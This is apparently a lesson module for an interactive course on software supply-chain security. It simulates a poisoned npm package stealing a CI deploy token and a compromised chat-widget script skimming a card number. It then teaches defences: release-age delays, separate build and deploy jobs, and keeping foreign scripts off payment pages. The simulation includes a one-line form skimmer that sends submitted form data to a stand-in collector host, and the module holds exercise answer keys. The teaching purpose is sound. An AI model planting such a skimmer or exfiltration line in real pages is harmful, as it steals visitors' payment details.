import { count, Response } from '../kit.js';

const COLLECT = 'collect.example';
const START = '2027-01-12T05:59:50Z';
const ago = (hours) => new Date(Date.parse(START) - hours * 3_600_000).toISOString();
const DAYS = 24;

/** The registry, as far as we need it. `patient`: the passenger has waited for days. */
const registry = (patient) => {
  const passenger = { to: `https://${COLLECT}/` };
  const v = (version, hours, deps, more) => ({ v: version, at: ago(hours), deps, ...more });
  return {
    'seat-map': { versions: [v('2.4.0', 31 * DAYS, { 'tiny-grid': '^1.0.0', 'color-steps': '^3.0.0' })] },
    'tiny-grid': { versions: [v('1.2.2', 290 * DAYS, { 'pad-text': '^1.3.0' })] },
    'pad-text': { versions: [v('1.3.1', 430 * DAYS), v('1.3.2', patient ? 5 * DAYS : 4, {}, { passenger })] },
    'color-steps': { versions: [v('3.1.0', 205 * DAYS)] },
    'moon-phase': { versions: [v('1.4.6', 64 * DAYS, { 'sun-angle': '^2.0.0', 'little-math': '^5.0.0' })] },
    'sun-angle': { versions: [v('2.0.3', 520 * DAYS, { 'little-math': '^5.0.0' })] },
    'little-math': { versions: [v('5.2.1', 77 * DAYS)] },
    'night-login': { versions: [v('3.2.0', 118 * DAYS, { 'cookie-box': '^2.1.0', 'sign-it': '^4.0.0' }), v('3.2.1', 9, { 'cookie-box': '^2.1.0', 'sign-it': '^4.0.0' })] },
    'cookie-box': { versions: [v('2.3.0', 160 * DAYS)] },
    'sign-it': { versions: [v('4.0.9', 340 * DAYS)] },
    vitest: { versions: [v('4.2.1', 19 * DAYS)] },
    wrangler: { versions: [v('4.177.0', 6 * DAYS)] },
  };
};
const TOKEN = 'cfat_Q7example0example0example0example0example';
const FLOW = '.github/workflows/deploy.yml';

/** What arrives at the stranger's own computer. */
const collect = (log) => ({ ms: 20, at: 'newyork', handle: async (request) => {
  log.push(await request.text());
  return new Response('ok');
} });
const waits = (log, patient) => async (s) => {
  if (patient) s.write('clue', 'Publish pad-text 1.3.2, five days ago', '+ pad-text@1.3.2', 'I read the same articles as you. So I have waited for five days, and done nothing. Nobody has noticed.');
  else s.write('clue', 'Publish pad-text 1.3.2, four hours ago', '+ pad-text@1.3.2', 'Eleven lines of code, and one person who looks after it. I have guessed the password of this person. Thousands of houses take this package along, and do not know its name.');
  let last = 0;
  for (let i = 0; i < 80 && !(s.world.builds?.at(-1)?.end != null); i++) {
    await s.sleep(1000);
    for (const text of log.slice(last)) {
      const { keys } = JSON.parse(text);
      const names = Object.keys(keys);
      if (names.length && !s.keys.size) {
        s.keys.add(Object.values(keys)[0]);
        s.write('loot', 'My parcel is open, on a computer in Chicago', `${names[0]}=${Object.values(keys)[0].slice(0, 9)}…`, 'It was in the same room. Now I can publish in the name of this observatory. They have even started me themselves.');
      } else if (!names.length) s.write('wall', 'My parcel is open, on a computer in Chicago', 'no key anywhere', 'Some tests, and nothing else. In ten seconds this computer will be thrown away.');
    }
    last = log.length;
  }
  if (!log.length) s.write('wall', 'Wait for a visitor', 'nobody has come', 'They have taken the old version. In a few hours somebody will notice, and mine will be gone.');
};
const night = (patient) => () => {
  const log = [];
  return { start: START, server: null, ci: { registry: registry(patient), secrets: { CLOUDFLARE_API_TOKEN: TOKEN } }, elsewhere: { [COLLECT]: collect(log) }, during: [{ at: 1000, do: (w) => w.build() }], stranger: { at: 0, plan: waits(log, patient) } };
};
const built = (r) => r.builds[0];
const took = (r) => built(r).jobs.flatMap((j) => j.steps).find((s) => s.took.length);
const awake = (r) => built(r).jobs.flatMap((j) => j.steps).find((s) => s.awake.length);
const pack = (r, name) => built(r).tree?.find((p) => p.name === name);
const said = (r) => built(r).jobs.flatMap((j) => j.steps).findLast((s) => !s.ok)?.said.at(-1);
const numbers = (r) => [['You have asked for', `${count(built(r).tree ?? [], (p) => !p.by)} packages`], ['Have come', `${built(r).tree?.length ?? 0} packages`], ['The stranger has', took(r) ? 'the key to our account' : 'nothing']];

/** The company with the chat bubble. On Thursday, somebody else has been in their house. */
const HELLO = "document.body.append('Hello! How can we help you?');";
const chat = (day) => ({ ms: 25, at: 'london', handle: () => new Response(day < 4 ? HELLO : `${HELLO}\ndocument.querySelector('form')?.addEventListener('submit', (e) => navigator.sendBeacon('https://${COLLECT}/', new FormData(e.target)));`, { headers: { 'content-type': 'text/javascript' } }) });
const CARD = '4000 0012 3456 7899';
const carla = { from: 'lisbon', name: 'Carla', at: 6000, do: async (v) => {
  const p = await v.open('/book');
  await v.sleep(4000);
  const r = await p.submit({ name: 'Carla', card: CARD });
  p.seen.after = r?.text.includes('See you') ?? false;
} };
const omar = { from: 'cairo', name: 'Omar', at: 500, do: (v) => v.open('/') };
const listens = (log) => async (s) => {
  for (let i = 0; i < 20 && !log.length; i++) await s.sleep(1000);
  const card = log.map((t) => new URLSearchParams(t).get('card')).find(Boolean);
  if (card) {
    s.people.add('Carla');
    s.write('loot', 'Listen at the page with the form', `name=Carla&card=${card.slice(0, 9)}…`, 'I have never touched the observatory. I have been in the house of the people who make the chat bubble.');
  } else s.write('wall', 'Listen at the page with the form', 'silence', 'Nobody has brought me anything.');
};
const page = (day) => { const log = []; return { elsewhere: { 'chat.example': chat(day), [COLLECT]: collect(log) }, people: [omar, carla], stranger: { at: 2000, plan: listens(log) }, collect: () => ({ log }) }; };
const cards = (r) => count(r.extra.log, (t) => t.includes('card='));
const screen = (r, who) => r.screens.find((s) => s.who === who);
const bubble = (r, who) => screen(r, who)?.blocks.some((b) => b.kind === 'bubble');

export default {
  id: 'package',
  files: { [FLOW]: 'night.yml', 'package.json': 'package.json.txt', '.npmrc': 'npmrc.txt' },
  steps: [
    {
      title: 'Nobody has changed anything',
      text: `
Nobody writes everything alone. For the phases of the moon, for the plan with the seats, and for the login we use a [[package]] each: code that somebody else has written and gives away.

Tomás likes it when everything is up to date. So every night at three, a [[build computer]] gets the newest versions, tests everything, and publishes our site. For the last step it has a key to our account.

It is Tuesday night. Our own code has been the same since Friday. Four hours ago, somebody has published a new version of a package called \`pad-text\`. It adds spaces to a text, and we have never heard of it.`,
      show: [FLOW, 'package.json'],
      guess: {
        ask: 'The build runs at three, as always. What does the stranger have after that?',
        options: ['Nothing. We do not use `pad-text`', 'Nothing. We have not changed anything', 'The key to our account'],
        right: (r) => (took(r) ? 2 : 0),
        why: (r) => `You have asked for ${count(built(r).tree, (p) => !p.by)} packages, and ${built(r).tree.length} have come, because packages use packages. \`seat-map\` needs \`tiny-grid\`, and this one needs \`pad-text\`. In the new version there is a passenger. It wakes up when \`npm test\` loads the code, and it can do there everything that **we** can do there. The key was in the same room.`,
      },
      views: ['build', 'parcel', 'notebook'],
      scene: night(false),
      read: numbers,
      more: { title: 'Is this really so common?', text: 'In May 2026, 84 poisoned versions of the packages of one well-known project appeared within six minutes [^seen.npm]. In April it was a password manager for the command line, for an hour and a half [^seen.bitwarden]. In March it was a package that is loaded more than a hundred million times a week, for about three hours [^seen.axios]. It is always the same way: somebody gets hold of the key of one person who looks after a package, and publishes in their name.' },
    },
    {
      title: 'Let others open it first',
      files: { 'package.json': 'repair.json.txt' },
      text: `
Look at the ages. Almost everything that came tonight is months old. The passenger was **four hours** old.

Such things are usually found within hours, because there are companies that open every new package and look inside. We only have to be a little less curious. There is a file for the habits of npm, \`.npmrc\`. With \`min-release-age\` it takes only versions that are at least so many **days** old.

But there is one thing that we want today. \`night-login\` 3.2.1 is nine hours old, and it closes a real hole. Tomás has already asked for it.`,
      open: ['.npmrc'], show: ['.npmrc', FLOW], run: 'Let the night come',
      goal: {
        say: 'Nothing comes into our house that is younger than three days. Only the repair of `night-login` may.',
        test: (r) => {
          const b = built(r);
          if (!b.tree) return `The build has stopped: “${said(r)}”`;
          if (took(r)) return `\`pad-text\` ${pack(r, 'pad-text').version} has come, four hours old, with its passenger.`;
          if (pack(r, 'night-login').version !== '3.2.1') return `No passenger. But \`night-login\` is still ${pack(r, 'night-login').version}, with the hole in it.`;
          return b.live != null || `Nothing was published: “${said(r)}”`;
        },
        met: 'The passenger is still in the registry. In three days it will not be there any more, because others have opened it. And the repair is live tonight.',
      },
      hints: [
        'Two lines. The first one is `min-release-age=3`.',
        'The second one names what may come at once. It ends with square brackets, because you can write it several times.',
        '`min-release-age-exclude[]=night-login`',
      ],
      answer: { '.npmrc': [['fund=false\n', 'fund=false\n\n# Let others open it first. In days.\nmin-release-age=3\nmin-release-age-exclude[]=night-login\n']] },
      because: 'Every package manager has this setting now, under a slightly different name. Three days is what GitHub’s own helper for updates waits since 2026 [^seen.cooldown]. A **repair for a hole that everybody knows** does not have to wait, because the people who use the hole do not wait either. So take the exception out again next week. This is a decision of a minute, and it would have stopped most of the attacks that you have read about.',
      views: ['parcel', 'build', 'notebook'],
      scene: night(false),
      read: (r) => [['pad-text', pack(r, 'pad-text')?.version ?? 'not installed'], ['night-login', pack(r, 'night-login')?.version ?? 'not installed'], ['The stranger has', took(r) ? 'the key to our account' : 'nothing']],
      more: { title: 'And the lock file?', text: 'npm writes down exactly which version of everything it has taken, in `package-lock.json`. Put this file into your repository. Then `npm ci` installs **exactly the same** tomorrow, on every computer. It protects all the days on which you do not update anything. `min-release-age` protects the moment in which you do. You need both.' },
    },
    {
      title: 'The one who can wait',
      text: `
The stranger can read, too. This one has published its version **five days** ago, and it has been asleep since then. Nobody has found it. For npm it is old enough.

So we ask another question. Not “how do I keep everybody out?”, but “what is in the room when somebody is in?”

Tomás has divided the work. \`build\` runs the foreign code, and leaves one finished file. \`deploy\` is a second, new computer. It takes the file and publishes it, and it runs nothing else.

\`env\` can stand in three places: at the top, for all computers. In a job, for this computer. Or in a single step.`,
      files: { [FLOW]: 'two.yml' },
      open: [FLOW], show: [FLOW], run: 'Let the night come',
      goal: {
        say: 'The passenger wakes up, and there is no key in the room. The new version still goes live.',
        test: (r) => {
          const s = took(r);
          if (s) return `The passenger has woken up at \`${s.say}\`, and the key was there.`;
          return built(r).live != null || `The stranger has nothing. But nothing was published either: “${said(r)}”`;
        },
        met: 'It was there, it was awake, and it has found some tests. The key was on another computer, on which nobody has ever loaded a package of ours.',
      },
      hints: [
        'Cut out the two lines with `env` at the top. Who needs the key?',
        'Only the last step. Below `- run: npx wrangler@…`, `env:` stands exactly below the word `run`.',
        '```\n      - run: npx wrangler@4.177.0 deploy dist/index.js --no-bundle\n        env:\n          CLOUDFLARE_API_TOKEN: ${{ secrets.CLOUDFLARE_API_TOKEN }}\n```',
      ],
      answer: { [FLOW]: [
        ['\nenv:\n  CLOUDFLARE_API_TOKEN: ${{ secrets.CLOUDFLARE_API_TOKEN }}\n', ''],
        ['      - run: npx wrangler@4.177.0 deploy dist/index.js --no-bundle\n', '      - run: npx wrangler@4.177.0 deploy dist/index.js --no-bundle\n        env:\n          CLOUDFLARE_API_TOKEN: ${{ secrets.CLOUDFLARE_API_TOKEN }}\n'],
      ] },
      because: 'Why two computers, and not just a key in the last step? Because whoever was awake once on a computer can change the other programs there, also Wrangler. Then it simply waits for the key to come. **A key and foreign code never belong on the same computer.** Give this key a small lock as well, as in the lesson before: one Worker, nothing else.',
      views: ['build', 'notebook', 'parcel'],
      scene: night(true),
      read: (r) => [['The passenger was', awake(r) ? 'awake' : 'asleep'], ['New version', built(r).live != null ? 'live' : 'not published'], ['The stranger has', took(r) ? 'the key to our account' : 'nothing']],
      more: { title: 'But now it lives in our Worker', text: 'Right. The finished file contains the code of all packages, and also the passenger. In a Worker, every package can write `import { env } from \'cloudflare:workers\'` and use what this Worker has [^env.import]. So put the treasure into another house: a small second Worker with the list of members and **no packages at all**, and between them a [[service binding|service binding]] with two or three questions that may be asked. The one with the many packages can then ask for one booking. It cannot ask for all of them.' },
    },
    {
      title: 'A name that sounds right',
      text: `
Carla would like to have her night in her calendar. Tomás asks his coding assistant for a package that makes calendar files. It knows four ways.

Coding assistants are good at this. But sometimes they invent a name that sounds right. In a test with five models in spring 2026, this happened in about 5 of 100 answers. And **127 names were invented by all five of them** [^seen.slop]. An invention that comes back again and again is an address that somebody can rent.`,
      show: null,
      choose: {
        ask: 'What do you take?',
        options: [
          { say: '`cloudflare-calendar-invite`: exactly the right name. One version, published yesterday. 38 downloads. The link to its code leads nowhere.', why: 'The assistant has invented this name, and not only for you. Last week somebody noticed, and since yesterday it exists. **A name that fits perfectly is not a proof.** Look at the age, the versions and the code.' },
          { say: '`ics-file`: 46 versions in seven years. Three people look after it. 210,000 downloads a week. It needs no other packages.', good: true, why: 'Old, used by many, looked after by several, and it brings nobody along. Nothing of this is a guarantee, but it is how you choose a person to give your key to.' },
          { say: '`icsfile`: the description is the same as above, word for word. Four versions, all from this month.', why: 'One little line is missing in the name. It waits for people who type quickly, and for assistants who remember almost correctly.' },
          { say: 'None. A calendar file is ten lines of text. The assistant writes them, with two tests.', good: true, why: 'Good, too. **A package that you do not have cannot be poisoned.** Since assistants write small things in a minute, many small packages are not worth it any more. But do not do this with logins, encryption or time zones: there, the many eyes on a good package are worth more.' },
        ],
      },
    },
    {
      title: 'The friendly bubble',
      text: `
There is a second way in which foreign code comes into our house, and it does not even need a build.

In the corner of our page there is a bubble: “How can we help you?” It is a [[script]] from another company. Our page has one line for it, and the browser of each visitor gets it from \`chat.example\`, fresh, every time.

On Monday, Tomás has read this script from the first to the last line. Then he put it on every page. On each evening of the week, Carla books a night and pays with her card.`,
      files: { 'src/index.js': 'index.js', 'wrangler.jsonc': 'wrangler.jsonc', [FLOW]: null, '.npmrc': null, 'package.json': null },
      show: ['src/index.js'],
      break: {
        claim: 'We have read every line of this script. It says hello, and nothing else. So the card number of Carla stays with us.',
        broken: (r) => cards(r) > 0,
        because: 'On Thursday, somebody has been in the house of the chat company. The address is the same, our page is the same, and nobody has told us. `<script src>` is not a file that you have. It is a promise to **run whatever will be there**, with everything that our page can do: read what people type, and send it anywhere. In June 2024, a script that was on more than 100,000 sites was sold to somebody new, and then it began to send visitors elsewhere [^js.polyfill].',
      },
      knobs: [{ id: 'day', label: 'It is', value: 1, options: [{ value: 1, label: 'Monday' }, { value: 2, label: 'Tuesday' }, { value: 3, label: 'Wednesday' }, { value: 4, label: 'Thursday' }] }],
      views: ['screen', 'notebook', 'answers'],
      scene: ({ k }) => page(k.day),
      read: (r) => [['Carla sees', screen(r, 'Carla')?.after ? '“Thank you!”' : 'an error'], ['The stranger has', cards(r) ? 'a card number' : 'nothing']],
    },
    {
      title: 'Not on this page',
      text: `
There are lists with which a page tells the browser who may do what. You know them from Lucía’s desk, and here they help, too. But first comes a simpler question.

**Does the bubble have to be here?** On the front page people have questions. On the page with the card number they have already decided.

It is Thursday.`,
      open: ['src/index.js'], show: ['src/index.js'],
      goal: {
        say: 'Omar still finds the bubble on the front page. What Carla types on the page with the form leaves the house in no direction but ours.',
        test: (r) => {
          if (cards(r)) return 'The card number of Carla has gone to a foreign computer, together with her name.';
          if (!screen(r, 'Carla')?.after) return 'The card number stays here. But Carla cannot book any more.';
          return bubble(r, 'Omar') || 'Carla is safe. But Omar has a question on the front page, and there is no bubble.';
        },
        met: 'The script of the stranger still exists, and Omar has even loaded it. There was nothing to read on his page.',
      },
      hints: [
        '`page` puts the bubble below everything. It could get a second value that says if we want it.',
        '`function page(html, chat = \'\')`, and in the text `${html}${chat}`. Then give it `CHAT` only for the front page.',
        'The front page: `return page(\'<h1>Quieto Observatory</h1>…\', CHAT);`',
      ],
      answer: { 'src/index.js': [
        ["Ask us in the corner.</p>');", "Ask us in the corner.</p>', CHAT);"],
        ['function page(html) {', "function page(html, chat = '') {"],
        ['${html}${CHAT}`, {', '${html}${chat}`, {'],
        ["    headers: { 'content-type': 'text/html; charset=utf-8' },", "    headers: {\n      'content-type': 'text/html; charset=utf-8',\n      'content-security-policy': `default-src 'self'; script-src ${chat ? \"'self' https://chat.example\" : \"'self'\"}; form-action 'self'`,\n    },"],
      ] },
      because: 'Another page is the best wall. Then write the list as well: `script-src \'self\'` on the page with the form, so that the bubble does not come back by accident next year. Cloudflare can show you every foreign script that the browsers of your visitors have really loaded, on every plan [^csm.free]. Look at this list once. Almost everybody finds something there that nobody remembers.',
      views: ['screen', 'notebook', 'answers'],
      scene: () => page(4),
      read: (r) => [['Omar sees the bubble', bubble(r, 'Omar') ? 'yes' : 'no'], ['Carla has booked', screen(r, 'Carla')?.after ? 'yes' : 'no'], ['The stranger has', cards(r) ? 'a card number' : 'nothing']],
    },
  ],
  ends: {
    keep: 'Every package and every foreign script is a person to whom you give a key. You will not know them all. So let others open new things first, keep keys and foreign code on different computers, and do not let guests into the room where people type their card number.',
    use: ['`min-release-age` in every project, today. It is one line.', 'A lock file in the repository, and `npm ci` on every build computer.', 'A build in two jobs: one runs foreign code, the other one has the key.', 'A page of its own for logins and payments, without a single foreign script.'],
    not: ['Updating everything every night, at once, because it feels safe.', 'A package for ten lines of code.', 'A name from an assistant, installed without a look at it.'],
    numbers: ['csm.free', 'csm.change', 'env.import', 'js.polyfill', 'seen.cooldown', 'seen.axios', 'seen.slop'],
    real: {
      title: 'Two computers',
      say: 'The habits of npm, and a workflow in which foreign code never meets the key.',
      files: [
        ['.npmrc', '# In days. Needs npm 11.10 or newer.\nmin-release-age=3\n\n# Something urgent? Name it, and take the line out again next week.\n# min-release-age-exclude[]=night-login'],
        [FLOW, `name: Deploy
on:
  push: { branches: [main] }

permissions:
  contents: read # this workflow may read our code, and nothing else

jobs:
  build: # runs foreign code. No key here.
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - run: npm ci # exactly what is in package-lock.json
      - run: npm test
      - run: npx wrangler deploy --dry-run --outdir dist
      - uses: actions/upload-artifact@v7
        with: { name: worker, path: dist }

  deploy: # has the key. No foreign code here.
    needs: build
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: actions/download-artifact@v8
        with: { name: worker, path: dist }
      - run: npx wrangler@4.177.0 deploy dist/index.js --no-bundle
        env:
          CLOUDFLARE_API_TOKEN: \${{ secrets.CLOUDFLARE_API_TOKEN }}
          CLOUDFLARE_ACCOUNT_ID: \${{ secrets.CLOUDFLARE_ACCOUNT_ID }}`],
        ['terminal', '# Who has come along?\nnpm ls --all\n\n# Why is this one here?\nnpm explain pad-text\n\n# How old is it, and who looks after it?\nnpm view pad-text time maintainers'],
      ],
      after: 'In the dashboard, open your domain, then “Security”, then “Web assets”, and look at the client-side resources. This is the list of scripts that your visitors have really loaded.',
    },
    connects: 'What the passenger was looking for is in [The key under the mat](#keys). Foreign code in the browser and foreign words in front of a model are the same problem once more: [The letter that gives orders](#letter). And how a new version gets to people without all of them being the test is in [Friday evening](#deploys).',
    ask: '/in-my-code Which packages come along without being named in package.json, and which of them run while we build? Show me where a key is in the same job as foreign code, and suggest a workflow in which they never meet. Then tell me which small packages I could replace with a few lines of my own.',
  },
  recall: [
    { q: 'A poisoned version of a package appears. What helps in the first hours, when nobody knows about it?', options: ['Taking the newest version at once, every day', 'Taking only versions that are a few days old', 'Looking for viruses in every package you take'], answer: 1, why: 'Others find it within hours. Whoever waits three days only hears about it.' },
    { q: 'Why does the key belong on another computer, and not only in another step?', options: ['Because a second step can only begin when the first one is over', 'Because foreign code can change the programs that run after it', 'Because a step cannot hide its key from the log of the next one'], answer: 1, why: 'Whoever was awake there once can wait for the key in the program that needs it.' },
    { q: 'You have read a foreign script, and it is harmless. What do you know about tomorrow?', options: ['Nothing. The browser gets it fresh each time', 'It stays harmless', 'Cloudflare checks it for me on every plan'], answer: 0, why: 'Everybody can see the list of scripts. To learn that one of them has changed, you need the large plan. So keep them away from your forms.' },
  ],
};
